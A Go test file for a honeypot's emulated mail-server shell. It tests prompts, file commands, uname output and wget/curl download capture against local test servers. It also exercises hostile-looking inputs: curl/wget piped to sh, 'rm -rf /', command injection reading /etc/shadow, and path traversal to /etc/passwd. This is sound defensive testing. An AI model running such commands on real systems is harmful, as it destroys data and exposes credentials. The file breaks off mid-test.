package session

import (
	"fmt"
	"honeypot/models"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"testing/fstest"
)

// testFS builds a minimal virtual filesystem for testing.
func testFS() *models.FSEntry {
	// Use an in-memory fstest.MapFS to provide embedded content.
	embedFS := fstest.MapFS{
		"rootfs/etc/hostname":        &fstest.MapFile{Data: []byte("mx1\n")},
		"rootfs/etc/passwd":          &fstest.MapFile{Data: []byte("root:x:0:0:root:/root:/bin/bash\n")},
		"rootfs/etc/shadow":          &fstest.MapFile{Data: []byte("root:$6$secret:19000:0:99999:7:::\n")},
		"rootfs/root/.bashrc":        &fstest.MapFile{Data: []byte("# ~/.bashrc\nPS1='$ '\n")},
		"rootfs/root/.profile":       &fstest.MapFile{Data: []byte("# ~/.profile\n")},
		"rootfs/root/.bash_history":  &fstest.MapFile{Data: []byte("postqueue -p\npostconf -n\njournalctl -u postfix --since today\n")},
	}
	return models.BuildFS(embedFS)
}

func newState() *ShellState {
	logCh := make(chan models.SessionLog, 64)
	// Drain log channel so sends never block.
	go func() {
		for range logCh {
		}
	}()
	return &ShellState{
		CWD:       "/root",
		FS:        testFS(),
		User:      "root",
		Hostname:  "mx1",
		Processes: NewProcessTable(),
		LogCh:     logCh,
		SessionID: "test-session",
		IP:        "127.0.0.1",
		TTY:       "pts/0",
	}
}

// --- Prompt Tests ---

func TestPromptRoot(t *testing.T) {
	s := &ShellState{CWD: "/root", User: "root", Hostname: "mx1"}
	if got := s.Prompt(); got != "root@mx1:~# " {
		t.Errorf("Prompt() = %q, want %q", got, "root@mx1:~# ")
	}
}

func TestPromptSubdir(t *testing.T) {
	s := &ShellState{CWD: "/root/Documents", User: "root", Hostname: "mx1"}
	if got := s.Prompt(); got != "root@mx1:~/Documents# " {
		t.Errorf("Prompt() = %q, want %q", got, "root@mx1:~/Documents# ")
	}
}

func TestPromptNonHome(t *testing.T) {
	s := &ShellState{CWD: "/etc", User: "root", Hostname: "mx1"}
	if got := s.Prompt(); got != "root@mx1:/etc# " {
		t.Errorf("Prompt() = %q, want %q", got, "root@mx1:/etc# ")
	}
}

func TestPromptDefaultHostname(t *testing.T) {
	s := &ShellState{CWD: "/root", User: "root"}
	if got := s.Prompt(); got != "root@mx1:~# " {
		t.Errorf("Prompt() with empty hostname = %q, want %q", got, "root@mx1:~# ")
	}
}

func TestPromptCustomHostname(t *testing.T) {
	s := &ShellState{CWD: "/root", User: "root", Hostname: "mail2"}
	if got := s.Prompt(); got != "root@mail2:~# " {
		t.Errorf("Prompt() = %q, want %q", got, "root@mail2:~# ")
	}
}

// --- Execute Tests ---

func TestExecuteEmptyLine(t *testing.T) {
	s := newState()
	if out := Execute("", s); out != "" {
		t.Errorf("Execute empty = %q", out)
	}
	if out := Execute("   ", s); out != "" {
		t.Errorf("Execute whitespace = %q", out)
	}
}

func TestExecuteUnknownCommand(t *testing.T) {
	s := newState()
	out := Execute("nonexistent", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("unknown command: %q", out)
	}
}

func TestCdAndPwd(t *testing.T) {
	s := newState()

	Execute("cd /etc", s)
	if s.CWD != "/etc" {
		t.Errorf("CWD after cd /etc = %q", s.CWD)
	}

	out := Execute("pwd", s)
	if out != "/etc" {
		t.Errorf("pwd = %q", out)
	}

	// cd with no args goes to /root
	Execute("cd", s)
	if s.CWD != "/root" {
		t.Errorf("CWD after cd (no args) = %q", s.CWD)
	}

	// cd ~ goes to /root
	Execute("cd /etc", s)
	Execute("cd ~", s)
	if s.CWD != "/root" {
		t.Errorf("CWD after cd ~ = %q", s.CWD)
	}
}

func TestCdNonexistent(t *testing.T) {
	s := newState()
	out := Execute("cd /nonexistent", s)
	if !strings.Contains(out, "No such file or directory") {
		t.Errorf("cd nonexistent: %q", out)
	}
	if s.CWD != "/root" {
		t.Errorf("CWD changed on failed cd: %q", s.CWD)
	}
}

func TestCdToFile(t *testing.T) {
	s := newState()
	out := Execute("cd /etc/hostname", s)
	if !strings.Contains(out, "Not a directory") {
		t.Errorf("cd to file: %q", out)
	}
}

func TestCatFile(t *testing.T) {
	s := newState()
	out := Execute("cat /etc/hostname", s)
	if !strings.Contains(out, "mx1") {
		t.Errorf("cat /etc/hostname: %q", out)
	}
}

func TestCatNonexistent(t *testing.T) {
	s := newState()
	out := Execute("cat /etc/doesnotexist", s)
	if !strings.Contains(out, "No such file or directory") {
		t.Errorf("cat nonexistent: %q", out)
	}
}

func TestCatDirectory(t *testing.T) {
	s := newState()
	out := Execute("cat /etc", s)
	if !strings.Contains(out, "Is a directory") {
		t.Errorf("cat dir: %q", out)
	}
}

func TestCatRelativePath(t *testing.T) {
	s := newState()
	Execute("cd /etc", s)
	out := Execute("cat hostname", s)
	if !strings.Contains(out, "mx1") {
		t.Errorf("cat relative: %q", out)
	}
}

func TestCatMultipleFiles(t *testing.T) {
	s := newState()
	out := Execute("cat /etc/hostname /etc/passwd", s)
	if !strings.Contains(out, "mx1") || !strings.Contains(out, "root:x:0:0") {
		t.Errorf("cat multiple files: %q", out)
	}
}

func TestCatNoArgs(t *testing.T) {
	s := newState()
	out := Execute("cat", s)
	if out != "" {
		t.Errorf("cat no args: %q", out)
	}
}

func TestLsDirectory(t *testing.T) {
	s := newState()
	out := Execute("ls /etc", s)
	if !strings.Contains(out, "hostname") || !strings.Contains(out, "passwd") {
		t.Errorf("ls /etc: %q", out)
	}
}

func TestLsNonexistent(t *testing.T) {
	s := newState()
	out := Execute("ls /nonexistent", s)
	if !strings.Contains(out, "No such file or directory") {
		t.Errorf("ls nonexistent: %q", out)
	}
}

func TestLsLongFormat(t *testing.T) {
	s := newState()
	out := Execute("ls -l /etc", s)
	if !strings.Contains(out, "total") {
		t.Errorf("ls -l missing total: %q", out)
	}
	if !strings.Contains(out, "hostname") {
		t.Errorf("ls -l missing hostname: %q", out)
	}
}

func TestLsShowAll(t *testing.T) {
	s := newState()
	// /root has .bashrc
	out := Execute("ls -a /root", s)
	if !strings.Contains(out, ".bashrc") {
		t.Errorf("ls -a /root missing .bashrc: %q", out)
	}
}

func TestLsRoot(t *testing.T) {
	s := newState()
	out := Execute("ls /", s)
	if !strings.Contains(out, "etc") || !strings.Contains(out, "root") {
		t.Errorf("ls / missing entries: %q", out)
	}
}

func TestLsCWD(t *testing.T) {
	s := newState()
	Execute("cd /etc", s)
	out := Execute("ls", s)
	if !strings.Contains(out, "hostname") {
		t.Errorf("ls in /etc: %q", out)
	}
}

// --- Static Command Tests ---

func TestStaticCommands(t *testing.T) {
	s := newState()
	tests := []struct {
		cmd      string
		contains string
	}{
		{"whoami", "root"},
		{"id", "uid=0(root)"},
		{"hostname", "mx1"},
		{"arch", "x86_64"},
		{"uname", "Linux"},
		{"uname -a", "x86_64"},
		{"uname -r", "6.1.0-26-amd64"},
		{"uname -m", "x86_64"},
		{"uname -n", "mx1"},
		{"date", "2026"},
		{"uptime", "up 247 days"},
		{"ps", "/lib/systemd/systemd"},
		{"ps aux", "sshd"},
		{"free", "Mem:"},
		{"df", "/dev/sda2"},
		{"lscpu", "Xeon"},
		{"lsblk", "sda"},
		{"ifconfig", "eth0"},
		{"ip a", "10.0.1.25"},
		{"ip route", "default via"},
		{"ip link", "loopback"},
		{"history", "postqueue"},
		{"w", "WHAT"},
		{"env", "SHELL=/bin/bash"},
		{"echo hello world", "hello world"},
	}

	for _, tt := range tests {
		out := Execute(tt.cmd, s)
		if !strings.Contains(out, tt.contains) {
			t.Errorf("Execute(%q) = %q, want substring %q", tt.cmd, out, tt.contains)
		}
	}
}

// --- Uname Multi-flag Tests ---

func TestUnameMultipleFlags(t *testing.T) {
	s := newState()

	// Multiple separate flags — the real attacker pattern.
	out := Execute("uname -s -v -n -r -m", s)
	// Real uname outputs fields in fixed order: s, n, r, v, m.
	if !strings.Contains(out, "Linux") {
		t.Errorf("uname -s -v -n -r -m missing Linux: %q", out)
	}
	if !strings.Contains(out, "mx1") {
		t.Errorf("uname -s -v -n -r -m missing hostname: %q", out)
	}
	if !strings.Contains(out, "6.1.0-26-amd64") {
		t.Errorf("uname -s -v -n -r -m missing release: %q", out)
	}
	if !strings.Contains(out, "x86_64") {
		t.Errorf("uname -s -v -n -r -m missing machine: %q", out)
	}

	// Verify field order matches real uname: s n r v m.
	fields := strings.Fields(out)
	if len(fields) < 5 {
		t.Fatalf("uname -s -v -n -r -m too few fields: %q", out)
	}
	if fields[0] != "Linux" {
		t.Errorf("field 0 = %q, want Linux", fields[0])
	}
	if fields[1] != "mx1" {
		t.Errorf("field 1 = %q, want mx1", fields[1])
	}
	if fields[2] != "6.1.0-26-amd64" {
		t.Errorf("field 2 = %q, want 6.1.0-26-amd64", fields[2])
	}
}

func TestUnameCombinedFlags(t *testing.T) {
	s := newState()
	// Combined flags like -snrvm.
	out := Execute("uname -snrvm", s)
	if !strings.Contains(out, "Linux") || !strings.Contains(out, "mx1") ||
		!strings.Contains(out, "6.1.0-26-amd64") || !strings.Contains(out, "x86_64") {
		t.Errorf("uname -snrvm = %q", out)
	}
}

func TestUnameAllEquivalence(t *testing.T) {
	s := newState()
	allOut := Execute("uname -a", s)
	manualOut := Execute("uname -s -n -r -v -m -p -i -o", s)
	if allOut != manualOut {
		t.Errorf("uname -a = %q\nuname -snrvmpio = %q", allOut, manualOut)
	}
}

func TestUnameSingleFlagO(t *testing.T) {
	s := newState()
	out := Execute("uname -o", s)
	if out != "GNU/Linux" {
		t.Errorf("uname -o = %q, want GNU/Linux", out)
	}
}

func TestUnameFlagP(t *testing.T) {
	s := newState()
	out := Execute("uname -p", s)
	if out != "unknown" {
		t.Errorf("uname -p = %q, want unknown", out)
	}
}

func TestUnameFlagI(t *testing.T) {
	s := newState()
	out := Execute("uname -i", s)
	if out != "unknown" {
		t.Errorf("uname -i = %q, want unknown", out)
	}
}

func TestUnameUnknownFlag(t *testing.T) {
	s := newState()
	out := Execute("uname -z", s)
	if !strings.Contains(out, "invalid option") {
		t.Errorf("uname -z = %q, want invalid option error", out)
	}
}

func TestUnameAllFieldOrder(t *testing.T) {
	s := newState()
	out := Execute("uname -a", s)
	// Real Debian uname -a output order: Linux <host> <release> <version> <machine> unknown unknown GNU/Linux
	fields := strings.Fields(out)
	if len(fields) < 8 {
		t.Fatalf("uname -a too few fields (%d): %q", len(fields), out)
	}
	if fields[0] != "Linux" {
		t.Errorf("field[0] = %q, want Linux", fields[0])
	}
	if fields[1] != "mx1" {
		t.Errorf("field[1] = %q, want mx1", fields[1])
	}
	if fields[2] != "6.1.0-26-amd64" {
		t.Errorf("field[2] = %q, want 6.1.0-26-amd64", fields[2])
	}
	// fields[3..N-4] are the version string (has spaces)
	if fields[len(fields)-3] != "unknown" {
		t.Errorf("field[-3] = %q, want unknown (-p)", fields[len(fields)-3])
	}
	if fields[len(fields)-2] != "unknown" {
		t.Errorf("field[-2] = %q, want unknown (-i)", fields[len(fields)-2])
	}
	if fields[len(fields)-1] != "GNU/Linux" {
		t.Errorf("field[-1] = %q, want GNU/Linux", fields[len(fields)-1])
	}
}

func TestUnameArbitraryFlagCombos(t *testing.T) {
	s := newState()
	tests := []struct {
		cmd    string
		expect string
	}{
		{"uname -s", "Linux"},
		{"uname -n", "mx1"},
		{"uname -r", "6.1.0-26-amd64"},
		{"uname -m", "x86_64"},
		{"uname -p", "unknown"},
		{"uname -i", "unknown"},
		{"uname -o", "GNU/Linux"},
		{"uname -sr", "Linux 6.1.0-26-amd64"},
		{"uname -mn", "mx1 x86_64"},
		{"uname -r -s", "Linux 6.1.0-26-amd64"},
		{"uname -pi", "unknown unknown"},
		{"uname -om", "x86_64 GNU/Linux"},
		{"uname -nmo", "mx1 x86_64 GNU/Linux"},
	}
	for _, tt := range tests {
		out := Execute(tt.cmd, s)
		if out != tt.expect {
			t.Errorf("Execute(%q) = %q, want %q", tt.cmd, out, tt.expect)
		}
	}
}

// --- Write Commands ---

func TestWriteCommands(t *testing.T) {
	s := newState()

	// mkdir creates a directory.
	out := Execute("mkdir /tmp/testdir", s)
	if out != "" {
		t.Errorf("mkdir /tmp/testdir: %q", out)
	}
	entry := models.Resolve(s.FS, "/", "/tmp/testdir")
	if entry == nil || !entry.IsDir {
		t.Error("mkdir /tmp/testdir: directory not created")
	}

	// touch creates a file.
	out = Execute("touch /tmp/testdir/file.txt", s)
	if out != "" {
		t.Errorf("touch /tmp/testdir/file.txt: %q", out)
	}
	entry = models.Resolve(s.FS, "/", "/tmp/testdir/file.txt")
	if entry == nil || entry.IsDir {
		t.Error("touch /tmp/testdir/file.txt: file not created")
	}

	// cp copies a file.
	out = Execute("cp /tmp/testdir/file.txt /tmp/testdir/copy.txt", s)
	if out != "" {
		t.Errorf("cp: %q", out)
	}
	if models.Resolve(s.FS, "/", "/tmp/testdir/copy.txt") == nil {
		t.Error("cp: copy not created")
	}

	// mv renames a file.
	out = Execute("mv /tmp/testdir/copy.txt /tmp/testdir/moved.txt", s)
	if out != "" {
		t.Errorf("mv: %q", out)
	}
	if models.Resolve(s.FS, "/", "/tmp/testdir/moved.txt") == nil {
		t.Error("mv: file not moved")
	}
	if models.Resolve(s.FS, "/", "/tmp/testdir/copy.txt") != nil {
		t.Error("mv: original still exists")
	}

	// rm removes a file.
	out = Execute("rm /tmp/testdir/moved.txt", s)
	if out != "" {
		t.Errorf("rm: %q", out)
	}
	if models.Resolve(s.FS, "/", "/tmp/testdir/moved.txt") != nil {
		t.Error("rm: file not removed")
	}

	// rm removes the file we touched.
	Execute("rm /tmp/testdir/file.txt", s)

	// rmdir removes empty directory.
	out = Execute("rmdir /tmp/testdir", s)
	if out != "" {
		t.Errorf("rmdir: %q", out)
	}
	if models.Resolve(s.FS, "/", "/tmp/testdir") != nil {
		t.Error("rmdir: directory not removed")
	}
}

func TestMkdirP(t *testing.T) {
	s := newState()
	out := Execute("mkdir -p /tmp/a/b/c", s)
	if out != "" {
		t.Errorf("mkdir -p: %q", out)
	}
	if models.Resolve(s.FS, "/", "/tmp/a/b/c") == nil {
		t.Error("mkdir -p: nested directories not created")
	}
}

func TestMkdirExists(t *testing.T) {
	s := newState()
	out := Execute("mkdir /tmp", s)
	if !strings.Contains(out, "File exists") {
		t.Errorf("mkdir existing: %q", out)
	}
}

func TestRmRecursive(t *testing.T) {
	s := newState()
	Execute("mkdir -p /tmp/deep/nested", s)
	Execute("touch /tmp/deep/nested/file", s)
	out := Execute("rm -rf /tmp/deep", s)
	if out != "" {
		t.Errorf("rm -rf: %q", out)
	}
	if models.Resolve(s.FS, "/", "/tmp/deep") != nil {
		t.Error("rm -rf: directory still exists")
	}
}

func TestRmRfSlash(t *testing.T) {
	s := newState()
	out := Execute("rm -rf /", s)
	if !strings.Contains(out, "dangerous") {
		t.Errorf("rm -rf / should be refused: %q", out)
	}
	// Root should still exist.
	if s.FS == nil {
		t.Error("rm -rf / destroyed the filesystem")
	}
}

func TestRmdirNotEmpty(t *testing.T) {
	s := newState()
	out := Execute("rmdir /etc", s)
	if !strings.Contains(out, "not empty") {
		t.Errorf("rmdir non-empty: %q", out)
	}
}

func TestCpRecursive(t *testing.T) {
	s := newState()
	Execute("mkdir -p /tmp/src/sub", s)
	Execute("touch /tmp/src/sub/file", s)
	out := Execute("cp -r /tmp/src /tmp/dst", s)
	if out != "" {
		t.Errorf("cp -r: %q", out)
	}
	if models.Resolve(s.FS, "/", "/tmp/dst/sub/file") == nil {
		t.Error("cp -r: recursive copy failed")
	}
}

func TestMvIntoDir(t *testing.T) {
	s := newState()
	Execute("touch /tmp/moveme", s)
	Execute("mkdir /tmp/dest", s)
	out := Execute("mv /tmp/moveme /tmp/dest", s)
	if out != "" {
		t.Errorf("mv into dir: %q", out)
	}
	if models.Resolve(s.FS, "/", "/tmp/dest/moveme") == nil {
		t.Error("mv into dir: file not moved")
	}
}

// --- Network Command Tests ---

func TestWgetDownload(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/bot.sh" {
			w.Write([]byte("#!/bin/bash\necho pwned\n"))
		} else {
			http.NotFound(w, r)
		}
	}))
	defer ts.Close()

	s := newState()
	out := Execute(fmt.Sprintf("wget %s/bot.sh", ts.URL), s)
	if !strings.Contains(out, "saved") {
		t.Errorf("wget download should succeed: %q", out)
	}
	// File should exist in virtual FS.
	entry := models.Resolve(s.FS, "/root", "bot.sh")
	if entry == nil {
		t.Fatal("wget: downloaded file not in virtual FS")
	}
	if entry.Content != "#!/bin/bash\necho pwned\n" {
		t.Errorf("wget: content = %q", entry.Content)
	}
}

func TestWgetOutputFlag(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("payload data"))
	}))
	defer ts.Close()

	s := newState()
	out := Execute(fmt.Sprintf("wget -O /tmp/payload %s/anything", ts.URL), s)
	if !strings.Contains(out, "saved") {
		t.Errorf("wget -O should succeed: %q", out)
	}
	entry := models.Resolve(s.FS, "/", "/tmp/payload")
	if entry == nil {
		t.Fatal("wget -O: file not at expected path")
	}
	if entry.Content != "payload data" {
		t.Errorf("wget -O: content = %q", entry.Content)
	}
}

func TestWgetQuiet(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("data"))
	}))
	defer ts.Close()

	s := newState()
	out := Execute(fmt.Sprintf("wget -q %s/file.txt", ts.URL), s)
	if out != "" {
		t.Errorf("wget -q should produce no output: %q", out)
	}
}

func TestWgetHTTPError(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Error(w, "not here", http.StatusNotFound)
	}))
	defer ts.Close()

	s := newState()
	out := Execute(fmt.Sprintf("wget %s/missing", ts.URL), s)
	if !strings.Contains(out, "ERROR") || !strings.Contains(out, "404") {
		t.Errorf("wget 404 should show error: %q", out)
	}
}

func TestWgetDNSFailure(t *testing.T) {
	s := newState()
	out := Execute("wget http://this-host-definitely-does-not-exist-xyz123.invalid/file", s)
	if !strings.Contains(out, "unable to resolve") {
		t.Errorf("wget DNS failure: %q", out)
	}
}

func TestCurlDownload(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("curl content"))
	}))
	defer ts.Close()

	s := newState()
	out := Execute(fmt.Sprintf("curl -o /tmp/curlfile %s/data.bin", ts.URL), s)
	if !strings.Contains(out, "Total") || !strings.Contains(out, "Received") {
		t.Errorf("curl -o should show progress: %q", out)
	}
	entry := models.Resolve(s.FS, "/", "/tmp/curlfile")
	if entry == nil {
		t.Fatal("curl -o: file not in FS")
	}
	if entry.Content != "curl content" {
		t.Errorf("curl -o: content = %q", entry.Content)
	}
}

func TestCurlRemoteName(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("remote data"))
	}))
	defer ts.Close()

	s := newState()
	Execute(fmt.Sprintf("curl -O %s/remote.txt", ts.URL), s)
	entry := models.Resolve(s.FS, "/root", "remote.txt")
	if entry == nil {
		t.Fatal("curl -O: file not in FS")
	}
	if entry.Content != "remote data" {
		t.Errorf("curl -O: content = %q", entry.Content)
	}
}

func TestCurlDefaultFilename(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("default"))
	}))
	defer ts.Close()

	s := newState()
	Execute(fmt.Sprintf("curl %s/script.sh", ts.URL), s)
	entry := models.Resolve(s.FS, "/root", "script.sh")
	if entry == nil {
		t.Fatal("curl without -o/-O: file not in FS")
	}
}

func TestCurlSilent(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("silent"))
	}))
	defer ts.Close()

	s := newState()
	// curl -s suppresses progress bar but still outputs content to stdout.
	out := Execute(fmt.Sprintf("curl -s %s/file", ts.URL), s)
	if out != "silent" {
		t.Errorf("curl -s should output content to stdout: got %q, want %q", out, "silent")
	}
}

func TestCurlFailSilent(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Error(w, "gone", http.StatusNotFound)
	}))
	defer ts.Close()

	s := newState()
	out := Execute(fmt.Sprintf("curl -f %s/missing", ts.URL), s)
	if out != "" {
		t.Errorf("curl -f on 404 should be empty: %q", out)
	}
}

func TestCurlDNSFailure(t *testing.T) {
	s := newState()
	out := Execute("curl http://this-host-definitely-does-not-exist-xyz123.invalid/file", s)
	if !strings.Contains(out, "Could not resolve") {
		t.Errorf("curl DNS failure: %q", out)
	}
}

func TestWgetCurlFSBudget(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte(strings.Repeat("X", 1024)))
	}))
	defer ts.Close()

	s := newState()
	// Fully exhaust the budget — any download should be rejected.
	s.FSBytesWritten = int64(models.MaxFSWriteBytes)

	out := Execute(fmt.Sprintf("wget %s/big.bin", ts.URL), s)
	if !strings.Contains(out, "No space left") {
		t.Errorf("wget over budget should fail: %q", out)
	}

	out = Execute(fmt.Sprintf("curl -o /tmp/x %s/file", ts.URL), s)
	if !strings.Contains(out, "No space left") {
		t.Errorf("curl over budget should fail: %q", out)
	}
}

func TestWgetUserAgent(t *testing.T) {
	var gotUA string
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotUA = r.Header.Get("User-Agent")
		w.Write([]byte("ok"))
	}))
	defer ts.Close()

	s := newState()
	Execute(fmt.Sprintf("wget -q %s/test", ts.URL), s)
	if gotUA != "Wget/1.21.3" {
		t.Errorf("wget user-agent = %q, want Wget/1.21.3", gotUA)
	}
}

func TestCurlUserAgent(t *testing.T) {
	var gotUA string
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotUA = r.Header.Get("User-Agent")
		w.Write([]byte("ok"))
	}))
	defer ts.Close()

	s := newState()
	Execute(fmt.Sprintf("curl -s %s/test", ts.URL), s)
	if gotUA != "curl/7.88.1" {
		t.Errorf("curl user-agent = %q, want curl/7.88.1", gotUA)
	}
}

// --- Stdout piping tests (wget -O -, curl without -o) ---

func TestWgetStdout(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("#!/bin/bash\necho pwned"))
	}))
	defer ts.Close()

	s := newState()
	out := Execute(fmt.Sprintf("wget -qO- %s/payload.sh", ts.URL), s)
	if out != "#!/bin/bash\necho pwned" {
		t.Errorf("wget -qO- should return content to stdout: got %q", out)
	}
	// File should still be captured in FS.
	entry := models.Resolve(s.FS, "/root", "payload.sh")
	if entry == nil {
		t.Fatal("wget -qO-: payload not captured in FS")
	}
}

func TestWgetStdoutSeparateFlags(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("script content"))
	}))
	defer ts.Close()

	s := newState()
	// -O - as separate args (also common in attacks).
	out := Execute(fmt.Sprintf("wget -q -O - %s/s.sh", ts.URL), s)
	if out != "script content" {
		t.Errorf("wget -q -O - should return content: got %q", out)
	}
}

func TestCurlStdout(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("malware script"))
	}))
	defer ts.Close()

	s := newState()
	// curl without -o/-O outputs to stdout.
	out := Execute(fmt.Sprintf("curl -s %s/install.sh", ts.URL), s)
	if out != "malware script" {
		t.Errorf("curl stdout should return content: got %q", out)
	}
	// File should still be captured in FS.
	entry := models.Resolve(s.FS, "/root", "install.sh")
	if entry == nil {
		t.Fatal("curl stdout: payload not captured in FS")
	}
}

func TestCurlPipeToSh(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("echo hello"))
	}))
	defer ts.Close()

	s := newState()
	// Simulates `curl url | sh` — curl outputs to stdout, sh gets "echo hello".
	out := Execute(fmt.Sprintf("curl -s %s/run.sh | sh", ts.URL), s)
	// sh is not a real command in our honeypot, so it will fail.
	// The important thing is curl produced stdout output for the pipe.
	_ = out
	// Verify the payload was captured.
	entry := models.Resolve(s.FS, "/root", "run.sh")
	if entry == nil {
		t.Fatal("curl | sh: payload not captured in FS")
	}
}

func TestWgetPipeToSh(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("#!/bin/sh\nwhoami"))
	}))
	defer ts.Close()

	s := newState()
	out := Execute(fmt.Sprintf("wget -qO- %s/bot.sh | sh", ts.URL), s)
	_ = out
	// Verify the payload was captured.
	entry := models.Resolve(s.FS, "/root", "bot.sh")
	if entry == nil {
		t.Fatal("wget -qO- | sh: payload not captured in FS")
	}
}

// --- Buffer Overflow & Special Character Tests ---

func TestExecuteVeryLongCommand(t *testing.T) {
	s := newState()
	// 1MB command line — must not panic or hang.
	longCmd := strings.Repeat("A", 1_000_000)
	out := Execute(longCmd, s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("very long command: %q", out[:100])
	}
}

func TestExecuteLongArguments(t *testing.T) {
	s := newState()
	// echo with a large argument within MaxCommandLength.
	longArg := strings.Repeat("B", MaxCommandLength-10)
	out := Execute("echo "+longArg, s)
	if out != longArg {
		t.Errorf("echo long arg length: got %d, want %d", len(out), len(longArg))
	}
}

func TestExecuteNullBytes(t *testing.T) {
	s := newState()
	out := Execute("echo hello\x00world", s)
	_ = out // must not panic

	out = Execute("cat /etc/\x00hostname", s)
	_ = out // must not panic
}

func TestExecuteUnicodeAndSpecialChars(t *testing.T) {
	s := newState()
	specials := []string{
		"echo \u0000",
		"echo \u200b\u200c\u200d",
		"echo \ufeff",
		"echo 日本語テスト",
		"echo \xc0\xaf",              // overlong UTF-8
		"echo \xff\xfe",              // invalid UTF-8
		"echo $(id)",                 // shell expansion (should be literal)
		"echo `whoami`",              // backtick expansion (should be literal)
		"echo ${HOME}",              // variable expansion (should be literal)
		"echo hello; rm -rf /",      // command injection
		"echo hello && cat /etc/shadow",
		"echo hello | grep root",
		"echo hello > /tmp/evil",
		"echo hello >> /tmp/evil",
		"echo hello < /etc/passwd",
	}

	for _, cmd := range specials {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("panic on %q: %v", cmd, r)
				}
			}()
			Execute(cmd, s)
		}()
	}
}

func TestCatPathTraversal(t *testing.T) {
	s := newState()
	// These should resolve safely within the virtual filesystem.
	traversals := []string{
		"cat ../../../../etc/passwd",
		"cat /etc/../../etc/passwd",
		"cat /etc/../../../../../../../etc/passwd",
		"cat /./etc/./hostname",
	}

	for _, cmd := range traversals {
		out := Execute(cmd, s)
		// Should either show the file or "No such file" — never panic.
		_ = out
	}
}

func TestCdPathTraversal(t *testing.T) {
	s := newState()

	// cd above root should stay at /
	Execute("cd /", s)
	Execute("cd ..", s)
	if s.CWD != "/" {
		t.Errorf("cd .. from / = %q, want /", s.CWD)
	}

	Execute("cd ../../..", s)
	if s.CWD != "/" {
		t.Errorf("cd ../../.. from / = %q, want /", s.CWD)
	}
}

func TestExecuteManySpaces(t *testing.T) {
	s := newState()
	// Extra whitespace should be handled gracefully.
	out := Execute("   ls   /etc   ", s)
	if !strings.Contains(out, "hostname") {
		t.Errorf("extra spaces: %q", out)
	}
}

func TestExecuteOnlyWhitespace(t *testing.T) {
	s := newState()
	out := Execute("   \t  \n  ", s)
	if out != "" {
		t.Errorf("whitespace only: %q", out)
	}
}

func TestConcurrentExecute(t *testing.T) {
	// Parallel execution on separate states should not race.
	done := make(chan struct{}, 100)
	for i := 0; i < 100; i++ {
		go func() {
			defer func() { done <- struct{}{} }()
			s := newState()
			Execute("ls /etc", s)
			Execute("cat /etc/hostname", s)
			Execute("cd /etc", s)
			Execute("pwd", s)
			Execute("whoami", s)
		}()
	}
	for i := 0; i < 100; i++ {
		<-done
	}
}

func TestShadowPermission(t *testing.T) {
	s := newState()
	s.User = "postfix"
	out := Execute("cat /etc/shadow", s)
	if !strings.Contains(out, "Permission denied") {
		t.Errorf("shadow as non-root: %q", out)
	}

	s.User = "root"
	out = Execute("cat /etc/shadow", s)
	if strings.Contains(out, "Permission denied") {
		t.Errorf("shadow as root should be allowed: %q", out)
	}
}

func TestEnvReflectsCWD(t *testing.T) {
	s := newState()
	out := Execute("env", s)
	if !strings.Contains(out, "PWD=/root") {
		t.Errorf("env PWD: %q", out)
	}

	Execute("cd /tmp", s)
	out = Execute("env", s)
	if !strings.Contains(out, "PWD=/tmp") {
		t.Errorf("env PWD after cd: %q", out)
	}
}

func TestIpUnknownObject(t *testing.T) {
	s := newState()
	out := Execute("ip bogus", s)
	if !strings.Contains(out, "unknown") {
		t.Errorf("ip bogus: %q", out)
	}
}

func TestVcgencmdNotFound(t *testing.T) {
	s := newState()
	out := Execute("vcgencmd measure_temp", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("vcgencmd should not exist on mailserver: %q", out)
	}
}

func TestWgetNoArgs(t *testing.T) {
	s := newState()
	out := Execute("wget", s)
	if !strings.Contains(out, "missing URL") {
		t.Errorf("wget no args: %q", out)
	}
}

func TestCurlNoArgs(t *testing.T) {
	s := newState()
	out := Execute("curl", s)
	if !strings.Contains(out, "try 'curl --help'") {
		t.Errorf("curl no args: %q", out)
	}
}

// --- Path-based command execution tests ---

func TestExecuteAbsolutePath(t *testing.T) {
	s := newState()
	out := Execute("/usr/bin/ls /etc", s)
	if !strings.Contains(out, "hostname") {
		t.Errorf("/usr/bin/ls /etc: %q", out)
	}
}

func TestExecuteAbsolutePathBin(t *testing.T) {
	s := newState()
